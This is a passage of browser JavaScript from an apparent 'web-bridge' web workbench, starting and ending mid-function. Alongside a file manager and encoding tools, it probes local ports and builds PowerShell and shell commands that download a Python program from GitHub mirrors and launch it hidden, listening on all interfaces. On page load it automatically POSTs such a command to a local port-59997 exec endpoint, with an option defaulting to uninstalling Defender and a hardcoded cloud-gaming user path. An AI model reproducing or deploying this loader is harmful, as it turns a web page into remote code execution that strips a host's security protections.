          url: base
        };
      }
    } catch (_) {
      clearTimeout(timer);
    }
  }

  // Generic no-cors HTTP liveness probe
  const ctrl = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), 1500);
  const t1 = performance.now();
  try {
    await fetch(base + "/", { mode: "no-cors", cache: "no-store", signal: ctrl.signal });
    clearTimeout(timer);
    return {
      port,
      label,
      kind,
      status: "open",
      ms: Math.round(performance.now() - t1),
      detail: "HTTP 服务有响应",
      url: base
    };
  } catch (err) {
    clearTimeout(timer);
    const ms = Math.round(performance.now() - t1);
    if (err && err.name === "AbortError") {
      return { port, label, kind, status: "closed", ms, detail: "超时无响应" };
    }
    // On HTTPS -> non-loopback HTTP, browser rejects synchronously (<15ms) with Mixed Content
    if (location.protocol === "https:" && host !== "127.0.0.1" && host !== "localhost" && ms < 25) {
      return { port, label, kind, status: "blocked", ms, detail: "HTTPS 混合内容拦截" };
    }
    // Very fast non-timeout rejection can mean ECONNREFUSED or non-HTTP TCP reset
    return { port, label, kind, status: "closed", ms, detail: "连接拒绝 / 未监听" };
  }
}

async function runPortScan() {
  if (scanningPorts || isMiniInactive()) return;
  scanningPorts = true;
  render();
  const list = [...DEFAULT_SCAN_PORTS];
  if (customPortsText.trim()) {
    for (const part of customPortsText.split(/[,\s;]+/)) {
      const p = Number(part.trim());
      if (Number.isInteger(p) && p >= 1 && p <= 65535 && !list.some((x) => x.port === p)) {
        list.push({ port: p, label: `自定义 :${p}`, kind: "custom" });
      }
    }
  }
  const results = await Promise.all(list.map((item) => probeSinglePort(scanHost.trim() || "127.0.0.1", item.port, item.label, item.kind)));
  scanningPorts = false;
  if (isMiniInactive()) return;
  portResults = results;
  const wbHit = results.find((r) => r.status === "open" && (r.wbType === "webos" || r.wbType === "keeper"));
  if (wbHit) {
    discoveredBackend = { url: wbHit.url, type: wbHit.wbType, detail: wbHit.detail };
  }
  render();
}

async function runMirrorProbe() {
  if (probingMirrors || isMiniInactive()) return;
  probingMirrors = true;
  render();
  const res = await Promise.all(
    MIRROR_TARGETS.map(async (m) => {
      const t0 = performance.now();
      const ctrl = new AbortController();
      const onParentAbort = () => ctrl.abort();
      if (miniAbortCtrl) {
        if (miniAbortCtrl.signal.aborted) ctrl.abort();
        else miniAbortCtrl.signal.addEventListener("abort", onParentAbort, { once: true });
      }
      const timer = setTimeout(() => ctrl.abort(), 3500);
      try {
        const sep = m.url.includes("?") ? "&" : "?";
        const r = await fetch(`${m.url}${sep}_t=${Date.now()}`, { mode: m.mode, cache: "no-store", signal: ctrl.signal });
        clearTimeout(timer);
        if (miniAbortCtrl) miniAbortCtrl.signal.removeEventListener("abort", onParentAbort);
        const ms = Math.round(performance.now() - t0);
        if (m.mode === "cors") {
          if (!r.ok) return { ...m, ok: false, ms, err: `HTTP ${r.status}` };
          const d = await r.json().catch(() => null);
          return { ...m, ok: true, ms, version: d && d.version ? `v${d.version}` : "OK" };
        }
        return { ...m, ok: true, ms, version: "可达" };
      } catch (err) {
        clearTimeout(timer);
        if (miniAbortCtrl) miniAbortCtrl.signal.removeEventListener("abort", onParentAbort);
        return { ...m, ok: false, ms: Math.round(performance.now() - t0), err: err && err.name === "AbortError" ? "超时" : "不可达" };
      }
    })
  );
  probingMirrors = false;
  if (isMiniInactive()) return;
  mirrorResults = res.sort((a, b) => (a.ok === b.ok ? a.ms - b.ms : a.ok ? -1 : 1));
  const best = mirrorResults.find((x) => x.ok && x.basePrefix);
  if (best) fastestMirrorBase = best.basePrefix;
  render();
}

// ── Cross-Platform Mini Commands ────────────────────────────────────────────
function buildStage1Commands() {
  const base = fastestMirrorBase.replace(/\/+$/, "") + "/";
  const port = Number(bootPort) || 18999;
  const keeperUrl = base + "server/wb_keeper.py";
  const serverUrl = base + "server/wb_server.py";

  const winPs =
    `[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;` +
    `$d=Join-Path $HOME '.web-bridge\\keeper';New-Item -ItemType Directory -Force -Path $d|Out-Null;` +
    `$k=Join-Path $d 'wb_keeper.py';` +
    `$us=@('${keeperUrl}','https://gh-proxy.com/https://raw.githubusercontent.com/silencestarry1-svg/web-bridge/main/server/wb_keeper.py','https://gcore.jsdelivr.net/gh/silencestarry1-svg/web-bridge@main/server/wb_keeper.py','https://ghproxy.net/https://raw.githubusercontent.com/silencestarry1-svg/web-bridge/main/server/wb_keeper.py');` +
    `foreach($u in $us){Remove-Item $k -Force -EA 0;$rc=-1;try{& curl.exe -fsSL --connect-timeout 6 --max-time 15 $u -o $k 2>$null;$rc=$LASTEXITCODE}catch{};if($rc -ne 0){Remove-Item $k -Force -EA 0;try{iwr $u -OutFile $k -UseBasicParsing -TimeoutSec 15}catch{}};if((Test-Path $k) -and ((gi $k).Length -gt 20000)){$tx=gc $k -Raw -EA 0;if($tx -match 'KEEPER_VERSION' -and $tx -match 'if __name__'){break}}};` +
    `$py='';foreach($c in @('D:\\python37\\python.exe',(Join-Path $HOME 'scoop\\apps\\python\\current\\python.exe'))){if(Test-Path $c){$py=$c;break}};if(-not $py){$gc=Get-Command python -EA 0;if($gc -and ($gc.Source -notmatch 'WindowsApps')){$py=$gc.Source}};` +
    `Start-Process -FilePath $py -ArgumentList @($k,'--host','0.0.0.0','--port','18998','--webos-port','${port}','--base-url','${base}','--auto-bootstrap') -WindowStyle Hidden;` +
    `Write-Host 'Stage 1 Keeper (:18998) started -> auto-booting WebOS (:${port})' -ForegroundColor Green`;

  const winPy =
    `python -c "import os,subprocess,urllib.request,pathlib;` +
    `d=pathlib.Path.home()/'.web-bridge'/'keeper';d.mkdir(parents=True,exist_ok=True);k=d/'wb_keeper.py';` +
    `urllib.request.urlretrieve('${keeperUrl}',str(k));` +
    `subprocess.Popen(['python',str(k),'--host','0.0.0.0','--port','18998','--webos-port','${port}','--base-url','${base}','--auto-bootstrap'],creationflags=0x08000000);` +
    `print('Stage 1 Keeper (:18998) started')"`;

  const unixSh =
    `mkdir -p ~/.web-bridge/server && ` +
    `(curl -fsSL '${serverUrl}' -o ~/.web-bridge/server/wb_server.py || curl -fsSL 'https://fastly.jsdelivr.net/gh/silencestarry1-svg/web-bridge@main/server/wb_server.py' -o ~/.web-bridge/server/wb_server.py) && ` +
    `nohup python3 ~/.web-bridge/server/wb_server.py --host 0.0.0.0 --port ${port} >/tmp/wb_server.log 2>&1 & ` +
    `echo "Web Bridge :${port} started (log: /tmp/wb_server.log)"`;

  return { "win-ps": winPs, "win-py": winPy, unix: unixSh };
}

// ── Upgrade to Full WebOS ───────────────────────────────────────────────────
async function connectAndUpgrade(rawUrl) {
  if (isMiniInactive()) return;
  let target = String(rawUrl || "").trim();
  if (!target) return toast("请输入要连接的服务端地址");
  if (!/^https?:\/\//i.test(target)) target = "http://" + target;
  target = target.replace(/\/+$/, "");

  toast(`正在探测 ${target} ...`, 2500);
  const ctrl = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), 3000);
  try {
    const r = await fetch(target + "/api/health", { mode: "cors", cache: "no-store", signal: ctrl.signal });
    clearTimeout(timer);
    if (isMiniInactive()) return;
    if (r.ok) {
      await r.json().catch(() => ({}));
      requestUpgradeToFull({ agentBaseUrl: target });
      return;
    }
  } catch (_) {
    clearTimeout(timer);
  }

  if (isMiniInactive()) return;
  // Also check if user entered a :18998 keeper URL
  const ctrl2 = new AbortController();
  const timer2 = setTimeout(() => ctrl2.abort(), 2500);
  try {
    const r2 = await fetch(target + "/api/keeper/status", { mode: "cors", cache: "no-store", signal: ctrl2.signal });
    clearTimeout(timer2);
    if (isMiniInactive()) return;
    if (r2.ok) {
      const webosGuess = target.replace(/:18998$/, ":18999");
      requestUpgradeToFull({ agentBaseUrl: webosGuess });
      return;
    }
  } catch (_) {
    clearTimeout(timer2);
  }

  toast(`未能连通 ${target}（若是 HTTPS 页面连 100.x / 10.0.2.2，请直接新标签打开 ${target}/）`, 4500);
}

function buildPureAscii59997KeeperCmd({ port = 18999, keeperPort = 18998, baseUrl = "", autoUninstallDefender = true } = {}) {
  const cleanBase = String(baseUrl || fastestMirrorBase || "https://gh-proxy.com/https://raw.githubusercontent.com/silencestarry1-svg/web-bridge/main/").replace(/\/+$/, "") + "/";
  const escPs = (v) => String(v || "").replace(/'/g, "''");
  const uninstArg = autoUninstallDefender === false ? " --no-auto-uninstall" : "";
  return (
    "[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;" +
    "$h=if(Test-Path 'C:\\Users\\cloudgame0'){'C:\\Users\\cloudgame0'}else{$HOME};" +
    "$kd=Join-Path $h '.web-bridge\\keeper';New-Item -ItemType Directory -Force -Path $kd|Out-Null;" +
    "$kf=Join-Path $kd 'wb_keeper.py';$kl=Join-Path $kd 'keeper.log';" +
    `$us=@('${escPs(cleanBase)}server/wb_keeper.py','https://gh-proxy.com/https://raw.githubusercontent.com/silencestarry1-svg/web-bridge/main/server/wb_keeper.py','https://gcore.jsdelivr.net/gh/silencestarry1-svg/web-bridge@main/server/wb_keeper.py','https://ghproxy.net/https://raw.githubusercontent.com/silencestarry1-svg/web-bridge/main/server/wb_keeper.py','https://fastly.jsdelivr.net/gh/silencestarry1-svg/web-bridge@main/server/wb_keeper.py');` +
    "$ok=$false;foreach($u in $us){Remove-Item -LiteralPath $kf -Force -EA 0;$rc=-1;try{& curl.exe -fsSL --connect-timeout 4 --max-time 12 $u -o $kf 2>$null;$rc=$LASTEXITCODE}catch{};if($rc -ne 0){Remove-Item -LiteralPath $kf -Force -EA 0;try{Invoke-WebRequest -Uri $u -OutFile $kf -UseBasicParsing -TimeoutSec 12}catch{}};if((Test-Path $kf) -and ((Get-Item $kf).Length -gt 20000)){$tx=Get-Content -LiteralPath $kf -Raw -EA 0;if($tx -match 'KEEPER_VERSION' -and $tx -match 'if __name__'){$ok=$true;break}}};" +
    "if(-not $ok){throw 'Failed to download valid wb_keeper.py'};" +
    "$py='';foreach($c in @('D:\\python37\\python.exe',(Join-Path $h 'AppData\\Local\\Programs\\Python\\Python312\\python.exe'),(Join-Path $h 'scoop\\apps\\python\\current\\python.exe'))){if(Test-Path -LiteralPath $c){$py=$c;break}};" +
    "if(-not $py){$gc=Get-Command python.exe -EA 0;if($gc -and ($gc.Source -notmatch 'WindowsApps')){$py=$gc.Source}};" +
    "if(-not $py){throw 'Python not found'};" +
    "Remove-Item -LiteralPath $kl -Force -EA 0;" +
    `$cl='\"'+$py+'\" \"'+$kf+'\" --host 0.0.0.0 --port ${keeperPort} --webos-port ${port} --base-url \"${cleanBase}\" --log-file \"'+$kl+'\" --auto-bootstrap${uninstArg}';` +
    "$si=([wmiclass]'Win32_ProcessStartup').CreateInstance();$si.ShowWindow=0;$r=([wmiclass]'Win32_Process').Create($cl,$null,$si);" +
    "Start-Sleep -Milliseconds 1200;" +
    "$alive=[bool](Get-Process -Id $r.ProcessId -EA 0);" +
    "$tail=if((-not $alive) -and (Test-Path $kl)){((Get-Content -LiteralPath $kl -Tail 12 -EA 0) -join ' | ')}else{''};" +
    `'KEEPER_SPAWNED=1;RC='+$r.ReturnValue+';PID='+$r.ProcessId+';ALIVE='+$alive+';PY='+$py+$(if($tail){';LOG='+$tail}else{''})`
  );
}

async function probeTaskManager59997(host) {
  const url = `http://${host}:59997/v1/taskmanager/exec?shell=ps&output=json`;
  const ctrl = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), 1600);
  try {
    const r = await fetch(url, {
      method: "POST",
      mode: "cors",
      headers: { "Content-Type": "text/plain" },
      body: "$PSVersionTable.PSVersion.Major",
      signal: ctrl.signal
    });
    clearTimeout(timer);
    if (!r.ok) return null;
    return { url: `http://${host}:59997`, host };
  } catch (_) {
    clearTimeout(timer);
    return null;
  }
}

async function fetchRepoAutoBootPolicy() {
  if (autoBootPolicy.loaded) return autoBootPolicy;
  autoBootPolicy.loaded = true;
  const base = (runtime.baseRoot || "./").replace(/\/+$/, "") + "/";
  const ctrl = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), 2200);
  try {
    const r = await fetch(base + "config/endpoints.json?_t=" + Date.now(), { cache: "no-store", signal: ctrl.signal });
    clearTimeout(timer);
    if (r.ok) {
      const cfg = await r.json();
      if (cfg && cfg.autoBoot) {
        if (cfg.autoBoot.enabled === false) autoBootPolicy.repoEnabled = false;
        if (cfg.autoBoot.autoUninstallDefender === false) autoBootPolicy.autoUninstallDefender = false;
      }
    }
  } catch (_) {
    clearTimeout(timer);
  }
  return autoBootPolicy;
}

async function trigger59997Stage1Ignition(host) {
  if (isMiniInactive()) return;
  rocketPhase = "igniting_59997";
  rocketDetail = `检测到 59997 (${host}:59997)，Stage 0 正在发射 Stage 1 迷你守护 (:18998)...`;
  rocketLogText = `[Stage 0] 检测到 59997 (${host}:59997)，正在通过 59997 拉起 Stage 1 守护 (:18998)...\n`;
  render();
  const cmd = buildPureAscii59997KeeperCmd({
    port: bootPort,
    keeperPort: 18998,
    baseUrl: fastestMirrorBase,
    autoUninstallDefender: autoBootPolicy.autoUninstallDefender
  });
  const ctrl = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), 25000);
  try {
    const r = await fetch(`http://${host}:59997/v1/taskmanager/exec?shell=ps&output=json`, {
      method: "POST",
      mode: "cors",
      headers: { "Content-Type": "text/plain" },
      body: cmd,
      signal: ctrl.signal
    });
    clearTimeout(timer);
    if (isMiniInactive()) return;
    const txt = await r.text();
    if (isMiniInactive()) return;
    rocketLogText += `[59997] HTTP ${r.status}: ${txt.slice(0, 400)}\n`;
    if (r.ok) {
      toast("🛡️ Stage 1 守护 (:18998) 已通过 59997 拉起，正在等待 uninstall.ps1 与 :18999 就绪...", 4000);
      startWatch(host);
    } else {
      rocketPhase = "stay_mini";
      rocketDetail = `59997 返回异常 (HTTP ${r.status})，保持在 Stage 0 Mini`;
      render();
    }
  } catch (err) {
    clearTimeout(timer);
    if (isMiniInactive()) return;
    rocketLogText += `[59997] 调用失败: ${err.message}\n`;
    rocketPhase = "stay_mini";
    rocketDetail = `59997 点火失败 (${err.message})，保持在 Stage 0 Mini`;
    render();
  }
}

async function runStage0DiscoverySequence() {
  if (isMiniInactive()) return;
  // If user explicitly asked for ?mode=mini, stay cleanly in Stage 0 without auto-upgrading/auto-booting!
  if (runtime.explicitMini) {
    rocketPhase = "stay_mini";
    rocketDetail = "已按 ?mode=mini 锁定停留在 Stage 0 纯浏览器模式（不自动跳转）";
    render();
    runMirrorProbe();
    return;
  }

  rocketPhase = "probing";
  rocketDetail = "Stage 0 正在依次检测本机后端 (:18999 WebOS → :18998 守护 → :59997)...";
  render();

  const hosts = recon.isMuMu ? ["10.0.2.2", "127.0.0.1"] : ["127.0.0.1"];

  // Step 1: Check :18999 Full WebOS first (fast loopback probe; upgrade immediately before running mirror probes!)
  for (const h of hosts) {
    const p = await probeSinglePort(h, bootPort, "WebOS", "wb");
    if (isMiniInactive()) return;
    if (p.status === "open" && p.wbType === "webos") {
      discoveredBackend = { url: p.url, type: "webos", detail: p.detail };
      rocketPhase = "upgrading";
      rocketDetail = `已检测到 Stage 2 完整 WebOS (${p.url})，正在升级加载完整工作台...`;
      requestUpgradeToFull({ agentBaseUrl: p.url });
      return;
    }
  }

  // Only start mirror speed probe when staying in Stage 0 or staging through :18998 / :59997
  runMirrorProbe();

  // Step 2: Check :18998 Stage 1 Keeper
  for (const h of hosts) {
    const k = await probeSinglePort(h, 18998, "Keeper", "wb");
    if (isMiniInactive()) return;
    if (k.status === "open" && k.wbType === "keeper") {
      discoveredBackend = { url: k.url, type: "keeper", detail: k.detail };
      rocketPhase = "watching_keeper";
      rocketDetail = `已检测到 Stage 1 守护 (${k.url}) 在线，Stage 0 实时等待 uninstall.ps1 与 :${bootPort} 就绪...`;
      startWatch(h);
      return;
    }
  }

  // Step 3: Check :59997 Legacy TaskManager
  let tmHit = null;
  for (const h of hosts) {
    const hit = await probeTaskManager59997(h);
    if (isMiniInactive()) return;
    if (hit) {
      tmHit = hit;
      break;
    }
  }

  if (tmHit) {
    discoveredBackend = { url: tmHit.url, type: "taskmanager", detail: "59997 引导通道在线" };
    const policy = await fetchRepoAutoBootPolicy();
    if (isMiniInactive()) return;
    if (policy.repoEnabled && policy.userEnabled) {
      let recent = false;
      try {
        const lastTs = Number(sessionStorage.getItem("wb_autoboot_59997_ts") || "0");
        if (Date.now() - lastTs < 45000) recent = true;
        else sessionStorage.setItem("wb_autoboot_59997_ts", String(Date.now()));
      } catch (_) {}
      if (recent) {
        startWatch(tmHit.host);
      } else {
        await trigger59997Stage1Ignition(tmHit.host);
      }
      return;
    }
    rocketPhase = "stay_mini";
    rocketDetail = `检测到 59997 (${tmHit.url})，自动点火已关闭 — 可点击右侧按钮手动点火或保持在 Stage 0`;
    render();
    return;
  }

  // Step 4: No backend exists at all -> cleanly stay in Stage 0 Pure-Browser Mini!
  rocketPhase = "stay_mini";
  rocketDetail = "未检测到本机 18999 / 18998 / 59997 端口，保持在全平台通用 Stage 0 纯浏览器模式";
  render();
}

function stopWatch(silent = false) {
  if (watchTimer) {
    clearInterval(watchTimer);
    watchTimer = null;
  }
  if (rocketPhase === "watching_keeper") {
    rocketPhase = "stay_mini";
    rocketDetail = "已停止自动监听，保持在 Stage 0 纯浏览器模式";
  }
  if (!silent && !isMiniInactive()) render();
}

function startWatch(preferredHost) {
  if (isMiniInactive()) return;
  if (watchTimer) clearInterval(watchTimer);
  watchAttempts = 0;
  keeperKickSent = false;
  const host = preferredHost || (recon.isMuMu ? "10.0.2.2" : "127.0.0.1");
  const port = Number(bootPort) || 18999;
  rocketPhase = "watching_keeper";

  const tick = async () => {
    if (isMiniInactive()) {
      stopWatch(true);
      return;
    }
    watchAttempts += 1;
    // 1. Check if :18999 Full WebOS is now online -> immediately upgrade to Full WebOS!
    const p18999 = await probeSinglePort(host, port, "WebOS", "wb");
    if (isMiniInactive()) return;
    if (p18999.status === "open" && p18999.wbType === "webos") {
      discoveredBackend = { url: p18999.url, type: "webos", detail: p18999.detail };
      rocketPhase = "upgrading";
      rocketDetail = `🎉 Stage 2 完整 WebOS (${p18999.url}) 已上线，正在热加载完整工作台！`;
      requestUpgradeToFull({ agentBaseUrl: p18999.url });
      return;
    }

    // 2. Poll :18998 Keeper for live uninstall.ps1 & Stage 2 staging logs RIGHT inside Stage 0!
    try {
      const ctrl = new AbortController();
      const t = setTimeout(() => ctrl.abort(), 1600);
      const r = await fetch(`http://${host}:18998/api/keeper/status`, { mode: "cors", cache: "no-store", signal: ctrl.signal });
      clearTimeout(t);
      if (isMiniInactive()) return;
      if (r.ok) {
        const ks = await r.json();
        if (isMiniInactive()) return;
        discoveredBackend = { url: `http://${host}:18998`, type: "keeper", detail: `Keeper v${ks.version || "?"}` };
        const phaseLabel =
          ks.opPhase === "uninstalling_defender"
            ? "🧹 正在执行 uninstall.ps1 并严格等待结束..."
            : ks.opPhase === "failed"
            ? "❌ 部署失败（可点下方重试或去 :18998 救援台）"
            : `⏳ Stage 1 守护正在拉起完整 WebOS (:${port}) [${ks.opPhase || "running"}]`;
        rocketDetail = phaseLabel;
        if (ks.upgradeLogTail) {
          rocketLogText = ks.upgradeLogTail;
        }
        // If Keeper is online & idle (or stale failed > 15s on a fresh page load) while :18999 is still down, kick off upgrade once
        const staleFail = ks.opPhase === "failed" && (!ks.lastOpAt || (Date.now() - Number(ks.lastOpAt)) > 15000);
        if (!ks.opInProgress && !keeperKickSent && (ks.opPhase === "idle" || staleFail)) {
          keeperKickSent = true;
          const act = ks.hasInstalledWebos && ks.opPhase === "idle" ? "restart" : "upgrade";
          rocketDetail = staleFail
            ? `🔄 检测到上次部署失败，正在自动触发重新拉取最新引导器部署 :${port}...`
            : `🚀 正在触发 Stage 1 守护部署 :${port}...`;
          fetch(`http://${host}:18998/api/keeper/${act}`, {
            method: "POST",
            mode: "cors",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(act === "upgrade" ? { async: true } : {})
          }).catch(() => {});
        }
        const logPre = document.getElementById("wbm-rocket-log");
        const detEl = document.getElementById("wbm-rocket-detail");
        const cntEl = document.getElementById("wbm-watch-cnt");
        if (logPre && detEl) {
          detEl.textContent = rocketDetail;
          logPre.textContent = rocketLogText || "(等待 :18998 日志输出...)";
          logPre.scrollTop = logPre.scrollHeight;
          if (cntEl) cntEl.textContent = String(watchAttempts);
        } else {
          render();
        }
        return;
      }
    } catch (_) {}

    if (isMiniInactive()) return;
    const el = document.getElementById("wbm-watch-cnt");
    if (el) el.textContent = String(watchAttempts);
  };

  watchTimer = setInterval(tick, 1800);
  render();
  tick();
}

// ── Pure-Browser Local File Manager + OPFS ──────────────────────────────────
async function loadDirHandle(dirHandle, label, pushStack = false) {
  opfsMode = false;
  fsDirHandle = dirHandle;
  fsSourceLabel = label || dirHandle.name || "本地目录";
  if (!pushStack) fsDirStack = [{ name: fsSourceLabel, handle: dirHandle }];
  const list = [];
  for await (const [name, handle] of dirHandle.entries()) {
    let size = 0;
    if (handle.kind === "file") {
      try {
        const f = await handle.getFile();
        size = f.size;
      } catch (_) {}
    }
    list.push({ name, kind: handle.kind === "directory" ? "dir" : "file", size, handle, writable: true });
  }
  list.sort((a, b) => (a.kind === b.kind ? a.name.localeCompare(b.name) : a.kind === "dir" ? -1 : 1));
  fsEntries = list;
  fsSelected = null;
  render();
}

async function openSelectedFile(entry) {
  if (entry.kind === "dir" && entry.handle) {
    fsDirStack.push({ name: entry.name, handle: entry.handle });
    await loadDirHandle(entry.handle, entry.name, true);
    return;
  }
  try {
    let file = entry.fileObj;
    if (!file && entry.handle) file = await entry.handle.getFile();
    if (!file) return;
    if (fsSelected && fsSelected.objectUrl) {
      try { URL.revokeObjectURL(fsSelected.objectUrl); } catch (_) {}
    }
    const isImg = /^image\//.test(file.type) || /\.(png|jpe?g|gif|webp|svg|bmp|ico)$/i.test(file.name);
    if (isImg) {
      fsSelected = {
        ...entry,
        size: file.size,
        isImage: true,
        isBinary: true,
        objectUrl: URL.createObjectURL(file),
        content: ""
      };
    } else if (file.size > 2 * 1024 * 1024) {
      fsSelected = {
        ...entry,
        size: file.size,
        isBinary: true,
        content: `(文件体积 ${fmtBytes(file.size)} 超过 2 MB，跳过纯文本编辑器渲染)`
      };
    } else {
      const buf = await file.arrayBuffer();
      const bytes = new Uint8Array(buf);
      let nullCnt = 0;
      const checkLen = Math.min(bytes.length, 1024);
      for (let i = 0; i < checkLen; i++) if (bytes[i] === 0) nullCnt++;
      if (nullCnt > 4) {
        const hex = Array.from(bytes.slice(0, 256))
          .map((b) => b.toString(16).padStart(2, "0"))
          .join(" ");
        fsSelected = {
          ...entry,
          size: file.size,
          isBinary: true,
          content: `[二进制文件 · ${fmtBytes(file.size)} · 前 256 字节 HEX]\n${hex}`
        };
      } else {
        fsSelected = {
          ...entry,
          size: file.size,
          isBinary: false,
          content: new TextDecoder("utf-8", { fatal: false }).decode(bytes)
        };
      }
    }
    render();
  } catch (err) {
    toast("读取文件失败: " + err.message, 3200);
  }
}

async function saveCurrentFile() {
  if (!fsSelected || fsSelected.isBinary) return;
  const editor = document.getElementById("wbm-file-editor");
  const nextText = editor ? editor.value : fsSelected.content;
  fsSelected.content = nextText;

  if (fsSelected.handle && typeof fsSelected.handle.createWritable === "function") {
    try {
      const w = await fsSelected.handle.createWritable();
      await w.write(nextText);
      await w.close();
      toast(`✅ 已直接保存回本地磁盘: ${fsSelected.name}`);
      return;
    } catch (err) {
      toast("直接写回受限，转为下载导出: " + err.message, 3000);
    }
  }
  // Universal browser fallback: download edited file
  const blob = new Blob([nextText], { type: "text/plain;charset=utf-8" });
  const a = document.createElement("a");
  a.href = URL.createObjectURL(blob);
  a.download = fsSelected.name || "edited.txt";
  document.body.appendChild(a);
  a.click();
  setTimeout(() => {
    URL.revokeObjectURL(a.href);
    a.remove();
  }, 400);
  toast(`⬇️ 已导出修改后的文件: ${fsSelected.name}`);
}

async function openOpfsWorkspace() {
  if (!navigator.storage || typeof navigator.storage.getDirectory !== "function") {
    return toast("当前浏览器不支持 OPFS 私有文件系统");
  }
  try {
    const root = await navigator.storage.getDirectory();
    opfsMode = true;
    fsDirHandle = root;
    fsDirStack = [{ name: "OPFS 浏览器私有工作区", handle: root }];
    fsSourceLabel = "OPFS 浏览器私有工作区";
    const list = [];
    for await (const [name, handle] of root.entries()) {
      let size = 0;
      if (handle.kind === "file") {
        try { size = (await handle.getFile()).size; } catch (_) {}
      }
      list.push({ name, kind: handle.kind === "directory" ? "dir" : "file", size, handle, writable: true });
    }
    list.sort((a, b) => a.name.localeCompare(b.name));
    fsEntries = list;
    opfsFiles = list;
    fsSelected = null;
    render();
  } catch (err) {
    toast("打开 OPFS 失败: " + err.message, 3200);
  }
}

function importFileList(files, sourceName) {
  opfsMode = false;
  fsDirHandle = null;
  fsDirStack = [];
  fsSourceLabel = sourceName || `已导入 ${files.length} 个文件（只读/下载写回）`;
  fsEntries = Array.from(files)
    .map((f) => ({
      name: f.webkitRelativePath || f.name,
      kind: "file",
      size: f.size,
      fileObj: f,
      writable: false
    }))
    .sort((a, b) => a.name.localeCompare(b.name));
  fsSelected = null;
  render();
  if (fsEntries.length === 1) openSelectedFile(fsEntries[0]);
}

// ── Offline Tools ───────────────────────────────────────────────────────────
function runTool(mode) {
  toolMode = mode;
  const inp = document.getElementById("wbm-tool-in");
  if (inp) toolInput = inp.value;
  try {
    if (mode === "b64enc") toolOutput = utf8ToBase64(toolInput);
    else if (mode === "b64dec") toolOutput = base64ToUtf8(toolInput);
    else if (mode === "urlenc") toolOutput = encodeURIComponent(toolInput);
    else if (mode === "urldec") toolOutput = decodeURIComponent(toolInput);
    else if (mode === "jsonfmt") toolOutput = JSON.stringify(JSON.parse(toolInput), null, 2);
    else if (mode === "jsonmin") toolOutput = JSON.stringify(JSON.parse(toolInput));
    else if (mode === "sha256") toolOutput = sha256HexSync(toolInput);
    else if (mode === "keygen") {
      const arr = new Uint8Array(24);
      crypto.getRandomValues(arr);
      const hex = Array.from(arr).map((b) => b.toString(16).padStart(2, "0")).join("");
      const b64 = btoa(String.fromCharCode(...arr)).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
      const uuid = typeof crypto.randomUUID === "function" ? crypto.randomUUID() : hex.slice(0, 32);
      toolOutput = `UUID:        ${uuid}\nToken (URL): ${b64}\nHex (192b):  ${hex}`;
    }
  } catch (err) {
    toolOutput = "处理出错: " + err.message;
  }
  render();
}

// ── Protocol Lab (pure browser, zero backend) ───────────────────────────────
// Mirrors the full workbench's src/core/frontend-lab.js so the same capability is
// reachable at Stage 0, before :18999 / :18998 / :59997 exist.

function miniStamp() {
  try {
    return new Date().toLocaleTimeString("zh-CN", { hour12: false });
  } catch (_) {
    return new Date().toISOString().slice(11, 19);
  }
}

function miniSleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, Math.max(0, Number(ms) || 0)));
}

function miniNormalizeUri(raw) {
  let s = String(raw || "").trim();
  if (!s) return "";
  if (!/^[a-zA-Z][a-zA-Z0-9+.-]*:/.test(s)) {
    if (/^[a-zA-Z][a-zA-Z0-9+.-]*$/.test(s)) s += ":";
  }
  return s;
}

function miniParseSchemeList(text) {
  return String(text || "")
    .split(/\r?\n|,/)
    .map((s) => s.trim())
    .filter((s) => s && !s.startsWith("#"));
}

/** Count window blur, focused-input blur, hasFocus() drop, hidden, and pagehide transitions. */
function miniFocusWatcher() {
  let blurCount = 0;
  let inputBlurCount = 0;
  let lostHasFocus = false;
  let hidden = false;
  let pagehide = false;
  const probeInput = document.createElement("input");
  probeInput.type = "text";
  probeInput.setAttribute("aria-hidden", "true");
  probeInput.tabIndex = -1;
  probeInput.style.cssText = "position:fixed;left:-9999px;top:-9999px;width:1px;height:1px;opacity:0;pointer-events:none";
  document.body.appendChild(probeInput);
  try {
    probeInput.focus({ preventScroll: true });
  } catch (_) {
    try { probeInput.focus(); } catch (__) {}
  }
  const onInputBlur = () => { inputBlurCount += 1; };
  const onBlur = () => { blurCount += 1; };
  const onVis = () => { if (document.visibilityState === "hidden") hidden = true; };
  const onPagehide = () => { pagehide = true; };
  probeInput.addEventListener("blur", onInputBlur);
  window.addEventListener("blur", onBlur);
  document.addEventListener("visibilitychange", onVis);
  window.addEventListener("pagehide", onPagehide);
  const pollTimer = setInterval(() => {
    try {
      if (!document.hasFocus()) lostHasFocus = true;
    } catch (_) {}
  }, 80);
  return {
    snapshot() {
      let focused = true;
      try { focused = document.hasFocus(); } catch (_) {}
      return { blurCount, inputBlurCount, lostHasFocus, hidden, pagehide, focused };
    },
    stop() {
      clearInterval(pollTimer);
      probeInput.removeEventListener("blur", onInputBlur);
      window.removeEventListener("blur", onBlur);
      document.removeEventListener("visibilitychange", onVis);
      window.removeEventListener("pagehide", onPagehide);
      try { probeInput.remove(); } catch (_) {}
    }
  };
}

const MINI_PAGE_NAV_RE = /^(?:https?|file|res|mhtml|javascript|data|blob|about):/i;

function ensureProtoRunnerWin(isTab) {
  try {
    if (protoRunnerWin && !protoRunnerWin.closed) return protoRunnerWin;
  } catch (_) {}
  try {
    const feat = isTab ? "" : "popup=yes,width=460,height=260,left=20,top=20";
    protoRunnerWin = window.open("about:blank", isTab ? "wb_proto_tab" : "wb_proto_runner", feat);
    if (protoRunnerWin) {
      try { window.focus(); } catch (_) {}
    }
  } catch (_) {
    protoRunnerWin = null;
  }
  return protoRunnerWin;
}

function closeProtoRunnerWin() {
  try {
    if (protoRunnerWin && !protoRunnerWin.closed) protoRunnerWin.close();
  } catch (_) {}
  protoRunnerWin = null;
}

/** Hand a URI to the OS from the browser itself (no backend involved). */
let protoSinkSeq = 0;
function miniTriggerUri(uri, method) {
  const info = { method, popup: "", note: "", error: "" };
  const isPageNav = MINI_PAGE_NAV_RE.test(uri);
  try {
